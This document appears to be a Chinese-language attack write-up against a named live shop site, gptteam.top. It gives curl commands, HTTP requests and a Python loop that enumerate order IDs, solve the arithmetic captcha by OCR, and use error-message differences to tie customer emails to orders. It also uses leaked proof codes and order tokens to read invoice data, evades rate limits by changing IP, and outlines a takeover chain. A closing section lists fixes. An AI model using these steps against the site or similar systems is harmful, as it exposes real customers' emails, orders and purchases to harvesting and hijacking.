# gptteam.top：订单存在性 + 邮箱归属三态 oracle + proof 解锁发票数据 + token 能力 URL 零鉴权

## 0. 面与指纹
- Cloudflare 前置；源站 FastAPI（校验失败回 `{"detail": ...}`），会话是 Flask itsdangerous 签名 cookie：`session=<base64payload>.<ts>.<hmac>`，payload 明文含 `lookup_pass`。
- `GET /health` → 200 `{"status":"healthy"}`。
- 相关端点在 `/static/js/shop.js`、`invoice.js`、`redeem.js` 里可全部读出：
  `/warranty/captcha`、`/warranty/check`、`/shop/cars`、`/shop/locks`、`/shop/quote`、`/shop/orders`、`/shop/orders/verify`、`/shop/orders/{token}`、`/shop/orders/{token}/status|close|invoice`、`/shop/my-orders`、`/shop/invoices/{order_id}`、`/shop/renewals*`、`/redeem/*`、`/payment/alipay/*`。
- 身份模型：**邮箱 = 第一身份**，`lookup_pass` 只证明「我填过这个邮箱并答对了算术题」，不证明邮箱所有权；第二层是每单一个 6 位购买凭证（proof，也出现在支付宝订单 subject 里）。

## 1. 前置条件
- 能访问目标；本机有 HTTP 代理时加 `--noproxy '*'`，否则 `-x` 走代理。
- 第一、二步零凭据；第三步需要任意邮箱的 `lookup_pass`（算术验证码可程序化求解，见 §3）。
- 知道候选邮箱 + 订单 id（§2 可枚举）；订单 token（32 位 base62）不可枚举，只能从泄露的链接/日志/Referer/浏览器历史拿。
- 频率限制：同 IP 连续请求约 12–20 次会 `429 {"detail":"操作太频繁，请 21 秒后再试"}`，退避 22–25s；取题本身不绑定 Cookie/IP。

## 2. 第一层 oracle：订单 id 存在性（零凭据）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0 Safari/537.36'
curl -sk --noproxy '*' -A "$UA" https://gptteam.top/shop/invoices/999999
# 404 {"detail":"没有这笔订单"}

curl -sk --noproxy '*' -A "$UA" https://gptteam.top/shop/invoices/100
# 403 {"detail":"请先完成验证码再查单"}
```
判据：
- **404 = 订单 id 不存在**；**403 = 订单存在**（即使你没有任何凭据）。
- 订单 id 自增且连续（同一时段实测 96 / 100 / 101 均存在），从 1 起顺序扫即可得出全站在售/历史订单集合。
- 批量脚本骨架：
```python
import requests
UA={'User-Agent':'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0 Safari/537.36'}
s=requests.Session()
for oid in range(1,1001):
    r=s.get(f'https://gptteam.top/shop/invoices/{oid}',headers=UA,timeout=15,proxies={'http':None,'https':None})
    if r.status_code==403: print('EXISTS',oid,r.json())
    elif r.status_code==404: pass
    elif r.status_code==429: time.sleep(23)
```

## 3. 第二层：为任意邮箱签发 lookup_pass（算术验证码）
```bash
curl -sk --noproxy '*' -A "$UA" https://gptteam.top/warranty/captcha
# 200 {"success":true,"token":"MTc5NDY2...","svg":"<svg ...>11+12=? 的明文折线</svg>","expires_in":300}
```
SVG 里每个字形就是 `<path d="M x y L x y ...">` 折线，噪声只有 `stroke="rgba(0,122,255,.28)"` 的贝塞尔曲线和 `rgba(60,60,67,.25)` 圆点。按 stroke 颜色剔除 → 按 x 聚类 → cairosvg 8 倍渲染 → tesseract(pSM 7/6/13) + ddddocr 投票，正则取 `A op B`，算 `+ - ×`。实测连续通过样本：`11+12=23`、`18-15=3`、`13+2=15`、`20+14=34`、`2+11=13`、`6x5=30`、`9x7=63`。
拿答案交题：
```bash
curl -sk --noproxy '*' -i -A "$UA" -X POST https://gptteam.top/warranty/check \
  -H 'Content-Type: application/json' \
  -d '{"email":"probe-a@example.com","code":null,"captcha_token":"MTc5NDY2...","captcha_answer":"23"}'
# 200
# Set-Cookie: session=eyJsb29rdXBfcGFzcyI6IHsiZW1haWwiOiAicHJvYmUtYUBleGFtcGxlLmNvbSIsICJ1bnRpbCI6IDE3OTQ2NzE3NjB9fQ...; path=/; Max-Age=1209600; httponly; samesite=lax; secure
# {"success":true,"has_warranty":false,"records":[],"original_code":null}
```
cookie 前段 base64 解码即 `{"lookup_pass":{"email":"probe-a@example.com","until":1794671760}}`。签名强制，密钥非默认，不要尝试伪造；正常拿即可。

## 4. 关键：同一订单 id 的三种 403 文案 = 邮箱归属 oracle
前提：为两个不同邮箱各拿一份 `lookup_pass`，然后对同一订单 id 发同一请求。

```http
GET /shop/invoices/100 HTTP/1.1
Host: gptteam.top
Cookie: session=<pass for probe-a@example.com>      # 若 probe-a 就是 order 100 的下单邮箱
```
```http
HTTP/1.1 403
{"detail":"请先输入这笔订单的购买凭证"}
```
```http
GET /shop/invoices/100 HTTP/1.1
Cookie: session=<pass for probe-b@example.com>      # 非订单邮箱
```
```http
HTTP/1.1 403
{"detail":"请先完成验证码再查单"}
```
三态完整表：

| 条件 | 状态码 | detail | 含义 |
|---|---|---|---|
| 订单 id 不存在 | 404 | `没有这笔订单` | 不存在 |
| 订单存在，无 pass / pass 邮箱不匹配 | 403 | `请先完成验证码再查单` | 存在，但订单不属于该邮箱（或未证明） |
| 订单存在，pass 邮箱 = 订单邮箱 | 403 | `请先输入这笔订单的购买凭证` | **该订单确实属于这个邮箱** |

交叉验证（必须两个方向都做，排除文案随机/缓存）：
- order 100：pass(probe-a) → 「凭证」；pass(probe-b) → 「验证码」。
- order 96：pass(probe-b) → 「凭证」；pass(probe-a) → 「验证码」。
同一 order id 文案随 pass 邮箱翻转、换 order id 又翻转回来 ⇒ 判定落在服务端按 `order_email == lookup_pass.email` 比较。

用途：验证者**不需要拥有该邮箱**，拿候选邮箱清单（撞库库、泄露名单、客服对话、发票抬头）逐个求 pass，再拿 order id 1..N 逐个探，即可建立「邮箱 ↔ 订单」映射，且能读到 `/shop/my-orders?email=` 里的订单元数据：
```bash
curl -sk --noproxy '*' -A "$UA" \
  "https://gptteam.top/shop/my-orders?email=probe-a@example.com" \
  -H "Cookie: session=<same pass>"
# 200 {"success":true,"orders":[{"order_id":100,"order_no_masked":"T2026111423…","what":"短期位 2 天","amount":"8.67","stage":"pending","created_at":"2026-11-14 23:20","has_proof_code":true,"paid":false,"invoice_status":"none"}]}
```
注意 `?email=` 必须与 session 内邮箱一致（大小写不敏感），否则 403。

## 5. 第三层：购买凭证（6 位）解锁发票数据
```http
POST /shop/orders/verify HTTP/1.1
Host: gptteam.top
Content-Type: application/json
Cookie: session=<pass for 订单邮箱>

{"order_id":100,"proof":"AAAAAA"}
```
```http
HTTP/1.1 400
{"detail":"凭证不对，还可以试 4 次"}
```
```http
POST /shop/orders/verify
{"order_id":100,"proof":"2VLJ4S"}

HTTP/1.1 200
{"success":true,"verified_until":1794671760,"method":"proof"}
```
- 每单仅 5 次尝试，错误响应会回显剩余次数；6 位码空间大，爆破不现实，正确路径是（a）从泄露订单页/支付宝 subject/`/shop/orders/{token}/status` 的 `proof_code` 拿，或（b）只做 §4 的归属确认，不碰 proof。
- 通过后 30 分钟内可直接读发票接口，**明文回显订单邮箱与金额**：
```bash
curl -sk --noproxy '*' "https://gptteam.top/shop/invoices/100" -H "Cookie: session=<已验证的同一 session>"
# 200 {"success":true,"order_id":100,"paid":false,"can_request":false,"amount":"8.67",
#      "order_email":"probe-a@example.com","deadline_text":"3 个工作日内","invoice":null,"files":[]}
```
付费单还会多返回 `files`（发票 PDF 列表），`/shop/invoices/{id}/file/{n}` 可下载。

## 6. 并列面：订单 token 是纯能力 URL（零鉴权）
```bash
curl -sk --noproxy '*' -A "$UA" \
  "https://gptteam.top/shop/orders/F3X8BsGsXaerBuddGQcgU2WByqFvArsU/invoice"
# 不带任何 Cookie/Authorization
# 200 {"success":true,"order_id":100,"tax_included":false,"paid":false,"can_request":false,
#      "amount":"8.67","order_email":"probe-a@example.com","deadline_text":"3 个工作日内","invoice":null,"files":[]}
```
同 token 还可用 `/status`、`/close` 读取/取消订单（见库内「订单 token 即唯一凭据」条目）。token 32 位 base62 不可枚举，但会出现在订单页 URL、分享链接、Referer、代理日志、客服工单里。

## 7. 零凭据自建订单，拿 token 形态与 proof 生成逻辑（复现用）
```bash
curl -sk --noproxy '*' -A "$UA" https://gptteam.top/shop/cars?code=
# 选一个 status=free / selectable=true 的 team_id + seat_kind

curl -sk --noproxy '*' -c /tmp/jar -X POST https://gptteam.top/shop/locks \
  -H 'Content-Type: application/json' \
  -d '{"team_id":11,"seat_kind":"short","email":"probe-a@example.com"}'

curl -sk --noproxy '*' -b /tmp/jar -X POST https://gptteam.top/shop/orders \
  -H 'Content-Type: application/json' \
  -d '{"team_id":11,"seat_kind":"short","email":"probe-a@example.com","months":1,"code":"","expected_amount":"8.67","tax_included":false,"invoice":null}'
# 200 {"success":true,"order_id":100,"order_url":"/shop/orders/F3X8...","pay_url":"https://qr.alipay.com/...", ...}
```
支付宝 subject 里带 6 位「凭证 XXXXXX」。订单 id 自增（本轮 96/100/101 连续），佐证 §2 可枚举。

## 8. 判据汇总（缺一不算成立）
1. `GET /shop/invoices/999999` → 404 `没有这笔订单`，`GET /shop/invoices/<存在id>` → 403 `请先完成验证码再查单`。
2. 任意邮箱答对算术题 → 200 且 Set-Cookie 中 base64 解出 `lookup_pass.email` 等于该邮箱。
3. 同一 order id 下，pass 邮箱=订单邮箱 → `请先输入这笔订单的购买凭证`；pass 邮箱≠订单邮箱 → `请先完成验证码再查单`；两笔订单交叉翻转。
4. `POST /shop/orders/verify` 正确 proof → 200 + `verified_until`；随后 `GET /shop/invoices/{id}` → 200 回显 `order_email` + `amount`。
5. `GET /shop/orders/{token}/invoice` 无 Cookie → 200 回显 `order_email` + `amount`。

## 9. 失败原因排查
| 现象 | 原因 / 处理 |
|---|---|
| `请先完成验证码再查单` 但以为有 pass | session 内 email 与订单邮箱不一致，或 Cookie 未带上/被覆盖；重新取 pass 并核对 base64 payload |
| 想靠 `?email=` 换邮箱 | 服务端以 session 内 email 为唯一主体；URL 参数不一致直接 403 |
| `凭证不对，还可以试 4 次` | proof 错；每单只有 5 次，用一次少一次，别在爆破上耗 |
| `429 操作太频繁` | IP 级限流，sleep 22–25s；换出口 IP 可继续 |
| OCR 读不出 | SVG 噪声未按 stroke 过滤 / 渲染倍数 <8 / 把末尾 `=`、`?` 当运算符；只取 `A op B` |
| 订单 token 404 | token 长度/字符集不对；32 位 base62，区分大小写 |
| `/payment/alipay/notify` 想伪造回调 | RSA2 验签强制，伪造返回 200 `fail`，订单 `paid` 不变；这条路不通 |

## 10. 影响与修复建议
- 影响：零成本的「订单 id 存在性枚举 + 邮箱归属确认」构成隐私 oracle；配合算术验证码可批量建立邮箱↔订单映射，再借 `my-orders`/`warranty/check`/`redeem/assign` 完成「确认邮箱 → 确认订单 → 取兑换码 → 绑到攻击者 Team」接管链；`/shop/orders/{token}/invoice`、`/status`、`/close` 把 token 当唯一凭据，链接一泄露即失守。
- 修复：
  1. 订单不存在与无权访问统一返回同一状态码/文案（去掉 404/403 区分），邮箱不匹配时也走同样的「需要凭证」响应，不泄露归属判定；
  2. 发票类读取一律要求 proof 验证或下单会话，`lookup_pass` 不能单独授权；
  3. proof 改为服务端一次性、带过期、按订单+邮箱绑定，并降低错误回显信息（不回剩余次数）；
  4. `/shop/orders/{token}/*` 读接口加会话/邮箱双层校验，token 只做定位不做授权；`close` 加二次确认与归属校验；
  5. 算术验证码换成不可离线 OCR 的方案，并对同 IP 的 captcha→check 链路做更严格限流。

## 11. 与库内既有 gptteam 条目的差异
- 本条核心是**三态 oracle（存在性 + 邮箱归属）与 proof/invoice 读链**，以及 `/shop/invoices/{id}` 在 proof 通过后回显 `order_email`+`amount`。
- 既有「算术验证码 → 任意邮箱 lookup_pass → my-orders/renewals/兑换码」条目覆盖的是身份层与订单元数据读取，其正文明确把 invoice 的存在性 oracle 与 proof 读发票列为未覆盖的旁支。
- 既有「订单 token 即唯一凭据 close/status/invoice」覆盖的是 token 能力 URL，不含订单 id 枚举、邮箱归属三态、proof 5 次限制与 verify 流程。